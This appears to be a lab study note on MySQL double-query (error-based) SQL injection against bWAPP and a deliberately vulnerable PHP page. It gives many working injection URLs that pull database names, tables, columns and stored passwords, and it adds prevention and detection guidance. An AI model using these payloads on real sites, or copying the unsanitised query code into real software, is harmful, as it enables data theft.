# Double Query Injection (DQI)

Double Query Injection (DQI) is an advanced form of SQL Injection (SQLi) that exploits database subqueries and aggregate functions to extract data or generate database errors revealing hidden information. It leverages multi-level query structures to trick the database engine into exposing results not otherwise accessible via standard SQLi methods.

## What is Double Query Injection

- Double Query Injection involves embedding one SQL query inside another — a subquery wrapped in a parent query. The outer query processes the result of the inner query, potentially triggering an identifiable error message or conditional logic failure if crafted precisely.[^5]

- In essence, unlike typical SQLi that inserts malicious input directly into an SQL statement, DQI operates through two query layers. The inner query retrieves unauthorized data, while the outer query manipulates or exposes this data through concatenation, aggregation, or grouping operations.


### How It Works

#### Requirement Mysql version - 5.7.29

- A simplified example illustrates the mechanics:

```sql
SELECT COUNT(*), CONCAT((SELECT database()), FLOOR(RAND()*2)) AS a
FROM information_schema.tables
GROUP BY a;
```

- When executed, the above query can yield a duplication error such as:

```text
ERROR 1062 (23000): Duplicate entry 'security1' for key 'group_key'
```

> This error message unintentionally reveals information — in this case, the current database name "security" — demonstrating how DQI leverages SQL’s internal error handling to extract information.[^5]


### Common Building Blocks

Double Query Injection commonly employs these SQL components:

- **Subqueries**: Queries nested within another query, evaluated first.

- **Aggregate Functions**: Such as `COUNT()` or `FLOOR()`, used to generate meaningful error responses.

- **Group By Clause**: Used to provoke unique or duplicated entries that lead to runtime database errors.

- **Rand() Function**: Often used to force random duplicates, producing exploitable database messages.[^5]


### Difference from Standard SQL Injection

| Feature | Standard SQL Injection | Double Query Injection |
| :-- | :-- | :-- |
| Query depth | Single-level | Multi-level (nested queries) |
| Output type | Direct data extraction | Error-based, indirect data leakage |
| Techniques | UNION, OR 'a'='a', etc. | Aggregation + Subquery exploitation |
| Detection complexity | Easier to detect | Harder to detect and sanitize [^3][^5][^7] |

### Prevention Techniques

To protect against Double Query Injection and other SQLi forms:

- Use **parameterized queries** or **prepared statements** to separate code from data.

- Implement **strict input validation** and **whitelisting** of acceptable values.

- Restrict **database error output** to the user interface to prevent data leaks.

- Regularly **monitor and sanitize database logs** for suspicious query patterns.

- Employ **Web Application Firewalls (WAFs)** with SQLi awareness.[^3][^4][^7]

### Summary

Double Query Injection represents a sophisticated SQL exploitation technique that chains queries together to cause specific database behavior, often through errors. Despite being an advanced attack, it can be prevented with secure coding practices, rigorous input validation, and robust query parameterization.

## Bee Box

- **Logging in via SSH:**

```bash
ssh -oHostKeyAlgorithms=+ssh-rsa root@192.0.2.236
```

```bash
mysql -V
```

- Connect to MySQL and select database:

```bash
mysql -u root -pbug
```

```sql
USE mysql;
```

- Show all databases

```sql
show databases;
```
- Create a new database named 'sqli_db'

```sql
CREATE DATABASE sqli_db;
```

- Switch to use the newly created database 'sqli_db'

```sql
USE sqli_db;
```

- Create a table named 'users' with columns for id, name, email, password, and enable status

```sql
CREATE TABLE users (
    id INT,                -- User ID as an integer
    name VARCHAR(50),      -- User's name, varchar with max length 50
    email VARCHAR(50),     -- User's email, varchar with max length 50
    password VARCHAR(50),  -- User's password, varchar with max length 50
    enable INT(1)          -- Status flag indicating if user is enabled (1) or disabled (0)
);
```

- Insert multiple user records into the 'users' table

```sql
INSERT INTO users(id, name, email, password, enable)
VALUES
    (1,'Krishna','Krishna@armour.com','e49r034',1),       -- Enabled user
    (2,'admin','admin@armour.com','password123',1),       -- Enabled admin user
    (3,'ankit','ankit@armour.com','123456',1),            -- Enabled user
    (4,'rahul','rahul@armour.com','123456',1),            -- Enabled user
    (5,'pooja','pooja@armour.com','123456',1),            -- Enabled user
    (6,'Vishal','Vishal@armour.com','12343221',0);        -- Disabled user
```

```sql
select * from users;
```

- Check server version and list databases:

```sql
SELECT version();
```

```sql
SHOW DATABASES;
```

- Test `RAND()` and simple arithmetic:

```sql
SELECT RAND();
```

```sql
SELECT RAND() - 4;
```

```sql
SELECT RAND() - 8;
```

```sql
SELECT RAND() * 4;
```

```sql
SELECT RAND() * 8;
```

```sql
SELECT FLOOR(7.14857440362552);
```

```sql
SELECT FLOOR(RAND() * 8);
```

```sql
SELECT FLOOR(RAND() * 8) AS a;
```

```sql
SELECT FLOOR(RAND() * 8) AS a;
```

- Count Tables / Columns and rows in `users`:

```sql
SELECT COUNT(*) FROM information_schema.tables;
```

```sql
SELECT COUNT(*) FROM information_schema.columns;
```

```sql
SELECT COUNT(*) FROM sqli_db.users;
```

- List tables and schemas; show current database:

```sql
SELECT table_name FROM information_schema.tables;
```

```sql
SELECT table_schema FROM information_schema.tables GROUP BY table_schema;
```

```sql
SELECT DATABASE();
```

```sql
SELECT (SELECT DATABASE());
```

- Simple `CONCAT` / hex prefixing to mark results:

```sql
SELECT CONCAT((SELECT DATABASE()));
```

```sql
SELECT CONCAT(0x3a,0x3a, (SELECT DATABASE()), 0x3a,0x3a);
```

```sql
SELECT CONCAT(0x3a,0x3a, (SELECT DATABASE()), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a;
```

- Use `information_schema` with `RAND()` to force multiple rows / infer results:

```sql
SELECT CONCAT(0x3a,0x3a, (SELECT DATABASE()), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.tables;
```

```sql
SELECT CONCAT(0x3a,0x3a, (SELECT DATABASE()), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns;
```

```sql
SELECT CONCAT(0x3a,0x3a, (SELECT DATABASE()), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.tables GROUP BY a;
```

- Count + concat for user/version/table inference:

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT DATABASE()), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.tables GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT USER()), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT VERSION()), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

> What each part does

|Part|What it does|
|---|---|
|`FROM information_schema.tables`|Uses the metadata table that lists all tables visible to the current user. Produces one row per table (so many rows).|
|`FLOOR(RAND() * 8)`|`RAND()` generates a pseudo-random float in `[0,1)`. Multiplying by `8` gives `[0,8)`. `FLOOR(...)` converts that to an integer in `{0,1,2,3,4,5,6,7}`. Evaluated per row, so each row gets a random bucket number 0–7.|
|`CONCAT(0x3a,0x3a, (SELECT DATABASE()), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a`|Builds a labeled string combining delimiters, the current database name, and a random bucket. Parts:• `0x3a` — hex for `:` so `0x3a,0x3a` -> `::` (clear delimiter).• `(SELECT DATABASE())` — returns the current database name (e.g. `armour_db`).• `FLOOR(RAND() * 8)` — random integer 0–7 appended to help split rows into buckets.Example result: `::armour_db::3` (aliased as `a`).|
|`SELECT COUNT(*), ... GROUP BY a`|`COUNT(*)` counts how many source rows fall into each group defined by `a`.`GROUP BY a` groups rows by the concatenated string (which includes the random bucket), producing up to 8 groups (0..7) with each group's row count and the corresponding `a` value.|

- Extract first table names from current database (by offset):

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT table_name FROM information_schema.tables WHERE table_schema = DATABASE() LIMIT 0,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT table_name FROM information_schema.tables WHERE table_schema = DATABASE() LIMIT 1,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT table_name FROM information_schema.tables WHERE table_schema = 'mysql' LIMIT 0,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT table_name FROM information_schema.tables WHERE table_schema = 'mysql' LIMIT 1,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT table_name FROM information_schema.tables WHERE table_schema = "mysql" LIMIT 2,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

- Enumerate columns for `users` table:

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT column_name FROM information_schema.columns WHERE table_name='users' LIMIT 0,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT column_name FROM information_schema.columns WHERE table_schema = DATABASE() AND table_name='users' LIMIT 0,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT column_name FROM information_schema.columns WHERE table_schema = DATABASE() AND table_name='users' LIMIT 1,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT column_name FROM information_schema.columns WHERE table_schema ='sqli_db' AND table_name='users' LIMIT 0,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

- Extract data from `users`:

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT id FROM users LIMIT 0,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT name FROM users LIMIT 0,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT name FROM users LIMIT 1,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

- bWAPP `users` table column enumeration:

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT column_name FROM information_schema.columns WHERE table_name='users' LIMIT 0,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT column_name FROM information_schema.columns WHERE table_name='users' LIMIT 1,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT column_name FROM information_schema.columns WHERE table_name='users' LIMIT 2,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

- Extract IDs, logins and passwords from `bWAPP.users`:

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT id FROM bWAPP.users LIMIT 0,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT id FROM bWAPP.users LIMIT 1,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT login FROM bWAPP.users LIMIT 0,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT login FROM bWAPP.users LIMIT 1,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT password FROM bWAPP.users LIMIT 0,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```

```sql
SELECT COUNT(*), CONCAT(0x3a,0x3a, (SELECT password FROM bWAPP.users LIMIT 1,1), 0x3a,0x3a, FLOOR(RAND() * 8)) AS a FROM information_schema.columns GROUP BY a;
```


```bash
vim connection.php
```

```php
<?php

$dbhost = "localhost";
$dbuser = "root";
$dbpass = "bug";
$dbname = "sqli_db";

$connection = mysqli_connect($dbhost, $dbuser, $dbpass, $dbname);

if (mysqli_connect_error()) {
    die("Database Connection Failed:" . mysqli_connect_error());
}

?>
```

```bash
vim double-query-injection.php
```

```php
<?php
// Include the database connection file, assumed to provide $connection
include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
<title>Double Query Injection</title>
</head>
<body>

<div style="margin-top:70px;color:#FFF; font-size:23px; text-align:center">
  <h1>
    <span class="style4">Error based string</span> <br>
    <font size="3" color="#666666">

    <?php

    // Check if the 'id' value is set in the GET request (from the URL)
    if (isset($_GET['id'])) {

        // Retrieve 'id' value from the user-provided GET parameter
        $id = $_GET['id'];

        // WARNING: This query is vulnerable to SQL injection!
        // It directly inserts unsanitized user input into the query string.
        $query = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";

        // For debugging: Uncomment the line below to see the actual query
        // echo $query . "</br>";

        // Execute the SQL query using the connection from the included file
        $result = mysqli_query($connection, $query);

        // If the query failed, output the error and stop the script
        if (!$result) {
            die("Database Query Failed" .
                print_r(mysqli_error($connection))
            );
        }

        // Iterate over the query result and output messages
        while ($row = mysqli_fetch_assoc($result)) {
            echo '<font color="#0000ff">';
            echo "Your ID in Our Database";
            echo "<br>";
            echo "Your User Name in Our Database";
            echo "</font>";
        }
    }
    ?>
    </font>
  </h1>
</div>

</body>
</html>
```

## Double Query Injection Exploitation Examples

- Normal ID lookup:
  
- http://192.0.2.239/sqli/double-query-injection.php?id=1

- Basic SQLi syntax tests:
  
- http://192.0.2.239/sqli/double-query-injection.php?id=1" --+

  http://192.0.2.239/sqli/double-query-injection.php?id=1" AND 1 --+

  http://192.0.2.239/sqli/double-query-injection.php?id=1" AND 0 --+


### Get Database Version

```sql
http://192.0.2.239/sqli/double-query-injection.php?id=1' AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a, (select version()), 0x3a,0x3a, floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```



### Get Database Name

```sql
http://192.0.2.239/sqli/double-query-injection.php?id=1' AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a, (select database()), 0x3a,0x3a, floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```



### Get Current Database User

```sql
http://192.0.2.239/sqli/double-query-injection.php?id=1' AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a, (select user()), 0x3a,0x3a, floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```



### Get Each Database Name from Server

- First database

```sql
http://192.0.2.239/sqli/double-query-injection.php?id=1' AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select table_schema from information_schema.tables GROUP BY table_schema limit 0,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

- Second database

```sql
http://192.0.2.239/sqli/double-query-injection.php?id=1' AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select table_schema from information_schema.tables GROUP BY table_schema limit 1,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

- Third database

```sql
http://192.0.2.239/sqli/double-query-injection.php?id=1' AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select table_schema from information_schema.tables GROUP BY table_schema limit 2,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```


### Get Each Table Name from Database

- First table

```sql
http://192.0.2.239/sqli/double-query-injection.php?id=1' AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select table_name from information_schema.tables where table_schema=database() limit 0,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

- Second table (in current database)

```sql
http://192.0.2.239/sqli/double-query-injection.php?id=1' AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select table_name from information_schema.tables where table_schema=database() limit 1,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

- Third table (in current database)

```sql
http://192.0.2.239/sqli/double-query-injection.php?id=1' AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select table_name from information_schema.tables where table_schema=database() limit 2,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

- Table from 'mysql'

```sql
http://192.0.2.239/sqli/double-query-injection.php?id=1' AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a,(select table_name from information_schema.tables where table_schema="mysql" limit 0,1),0x3a,0x3a,floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

### Get Column Names from Tables

- First column from 'users' table

```sql
http://192.0.2.239/sqli/double-query-injection.php?id=1' AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a, (select column_name from information_schema.columns where table_name="users" AND table_schema=database() limit 0,1), 0x3a,0x3a, floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

- Second column from 'users' table

```sql
http://192.0.2.239/sqli/double-query-injection.php?id=1' AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a, (select column_name from information_schema.columns where table_name="users" AND table_schema=database() limit 1,1), 0x3a,0x3a, floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```


### Get Row Data from Specific Columns

- First row from 'id' column in 'users' table

```sql
http://192.0.2.239/sqli/double-query-injection.php?id=1' AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a, (select id from users limit 0,1), 0x3a,0x3a, floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

- Second row from 'id' column in 'users' table

```sql
http://192.0.2.239/sqli/double-query-injection.php?id=1' AND (
  select 1 from (
    select count(*), concat(0x3a,0x3a, (select id from users limit 1,1), 0x3a,0x3a, floor(rand()*2)) a
    from information_schema.columns group by a
  ) b
) --+
```

## Detection

Double-query injection is *error-based*: the attack works by deliberately provoking a database error whose text carries the extracted data. That makes the error itself the telemetry, and it means this technique is loud in a way blind injection is not.

- **Database errors reaching the application at all — the primary signal.** In a healthy application, a parameterised query against a stable schema produces essentially no errors. A rising rate of SQL errors is either a broken deploy or injection, and both need attention. Alert on the rate rather than the individual error.

- **The duplicate-entry signature specifically.** This technique depends on `ER_DUP_ENTRY` (MySQL error `1062`) raised by `GROUP BY` over a `RAND()`-seeded derived column, or its equivalents in other engines. A burst of duplicate-key errors on a `SELECT` — a statement that should never raise one — is close to unambiguous. Log the database error code, not just the message.

- **`RAND()`, `FLOOR()`, `COUNT()` and `GROUP BY` in queries the application never writes.** The forced-collision construction is highly distinctive. Where query logging is available, alerting on `FLOOR(RAND(0)*2)` and `EXTRACTVALUE`/`UPDATEXML` catches the standard payloads directly.

- **Error text reaching the HTTP response.** Grep your own responses for `SQL syntax`, `Duplicate entry`, `mysql_fetch`, `ORA-`, `PG::`, `SQLSTATE`. Any hit is both a finding and the channel this attack reads. This is a self-audit you can run continuously.

- **Extraction cadence.** Error-based injection retrieves data in small pieces, so it produces many near-identical requests to one endpoint, each differing only in an offset or a `LIMIT` clause, each returning an error. The volume plus the uniformity is the shape.

> [!warning]
> **Suppressing errors is not the fix.** Turning off error display removes the attacker's oracle and *also* removes your detection, converting a loud attack into a blind one that still works. Generic user-facing messages plus full server-side error logging keeps both properties. See [[Disable-PHP-Error-Display]] for the mechanics, and treat the parameterised query as the actual remedy.

## References

- [PortSwigger Web Security Academy — SQL injection](https://portswigger.net/web-security/sql-injection)
- [OWASP — SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [OWASP WSTG — 4.7.5 Testing for SQL Injection (WSTG-INPV-05)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection)
- [OWASP Cheat Sheet — SQL Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [CWE-89 — Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html)
- [OWASP Top 10:2021 — A03 Injection](https://owasp.org/Top10/A03_2021-Injection/)
- [MySQL Reference Manual — `GROUP BY` and aggregate functions](https://dev.mysql.com/doc/refman/8.4/en/group-by-functional-dependence.html)
- [MySQL Reference Manual — `RAND()`](https://dev.mysql.com/doc/refman/8.4/en/mathematical-functions.html#function_rand)
- [MySQL Reference Manual — Information Schema](https://dev.mysql.com/doc/refman/8.4/en/information-schema.html)
- [PortSwigger Web Security Academy — Examining the database](https://portswigger.net/web-security/sql-injection/examining-the-database)

---

## Related
- [[Error-based-Basic-Injection]] — DQI surfaces via errors
- [[Using-information_schema-for-SQL-Injection]] — schema targeted by DQI
- [[Types-of--SQL-Injections(SQLi)]] — classifies this technique
- [[Payloads-for-error-based-SQL-injection-to-extract-information]] — related extraction payloads
- [[Sqlmap]] — automates DQI exploitation
